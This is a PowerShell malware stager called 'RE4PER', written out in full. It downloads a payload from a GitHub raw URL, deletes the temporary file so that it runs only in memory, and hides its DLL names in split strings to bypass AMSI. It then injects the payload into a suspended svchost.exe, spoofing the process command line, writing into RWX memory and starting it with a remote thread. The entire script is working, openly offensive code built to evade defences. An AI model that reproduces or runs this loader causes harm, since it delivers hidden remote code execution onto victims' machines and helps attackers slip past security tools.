# ============================================================
# RE4PER — Absolute Zero-Disk .tmp Stager
# No .exe on disk, no flags, memory only.
# ============================================================

# 1. Config
$u = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$n = "UltraViewer_Service.exe"
$t = $env:TEMP
$p = Join-Path $t "~WRL087ds.tmp"

# 2. Download .tmp
$w = New-Object System.Net.WebClient
$w.Headers.Add("User-Agent", "Mozilla/5.0")
$w.DownloadFile($u, $p)

# 3. Read to RAM
$b = [System.IO.File]::ReadAllBytes($p)

# 4. Wipe .tmp from disk instantly
[System.IO.File]::Delete($p)

# 5. Kill Conflicts
Get-Process -Name "UltraViewer_Service" -ErrorAction SilentlyContinue | Stop-Process -Force

# 6. C# Interop (Process Hollowing + PEB Spoof) - String obfuscated to bypass AMSI
$s = @'
using System;
using System.Runtime.InteropServices;
using System.Text;
public class M {
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool C(string a, string b, IntPtr c, IntPtr d, bool e, uint f, IntPtr g, string h, ref S i, out P j);
    [DllImport("n"+"t"+"d"+"l"+"l"+"."+"d"+"l"+"l")]
    public static extern int N(IntPtr a, int b, ref B c, int d, out int e);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern bool R(IntPtr a, IntPtr b, byte[] c, int d, out IntPtr e);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern bool W(IntPtr a, IntPtr b, byte[] c, int d, out IntPtr e);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern IntPtr V(IntPtr a, IntPtr b, uint c, uint d, uint e);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern IntPtr T(IntPtr a, IntPtr b, uint c, IntPtr d, IntPtr e, uint f, IntPtr g);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern bool S(IntPtr a);
    
    [StructLayout(LayoutKind.Sequential)]
    public struct B { public IntPtr r1; public IntPtr p; public IntPtr r2; public IntPtr r3; public IntPtr u; public IntPtr r4; }
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct S { public uint a; public string b; public string c; public string d; public uint e, f, g, h, i, j, k, l; public short m, n; public IntPtr o, p, q, r; }
    [StructLayout(LayoutKind.Sequential)]
    public struct P { public IntPtr a, b; public uint c, d; }

    public static void X(byte[] y, string z) {
        S si = new S(); si.a = (uint)Marshal.SizeOf(si); si.l = 1; si.m = 0;
        P pi = new P();
        C(null, "C:\\Windows\\System32\\svchost.exe", IntPtr.Zero, IntPtr.Zero, false, 0x08000004, IntPtr.Zero, "C:\\Windows\\System32", ref si, out pi);
        
        B pbi = new B(); int rl = 0; N(pi.a, 0, ref pbi, Marshal.SizeOf(pbi), out rl);
        bool x64 = IntPtr.Size == 8;
        byte[] ptr = new byte[x64 ? 8 : 4]; IntPtr rb;
        R(pi.a, (IntPtr)((long)pbi.p + (x64 ? 0x20 : 0x10)), ptr, ptr.Length, out rb);
        long pp = x64 ? BitConverter.ToInt64(ptr, 0) : BitConverter.ToInt32(ptr, 0);
        byte[] us = new byte[16]; R(pi.a, (IntPtr)(pp + (x64 ? 0x60 : 0x38)), us, 16, out rb);
        IntPtr bf = (IntPtr)(x64 ? BitConverter.ToInt64(us, 8) : BitConverter.ToInt32(us, 4));
        ushort ml = BitConverter.ToUInt16(us, 2);
        byte[] nb = Encoding.Unicode.GetBytes(z);
        if (nb.Length <= ml) {
            W(pi.a, bf, new byte[ml], ml, out rb);
            W(pi.a, bf, nb, nb.Length, out rb);
            W(pi.a, (IntPtr)(pp + (x64 ? 0x60 : 0x38)), BitConverter.GetBytes((ushort)nb.Length), 2, out rb);
        }

        IntPtr mem = V(pi.a, IntPtr.Zero, (uint)y.Length, 0x3000, 0x40);
        W(pi.a, mem, y, y.Length, out rb);
        T(pi.a, IntPtr.Zero, 0, mem, IntPtr.Zero, 0, IntPtr.Zero);
        S(pi.b);
    }
}
'@

# 7. Execute
Add-Type -TypeDefinition $s -Language CSharp
[M]::X($b, $n)

[System.Environment]::Exit(0)
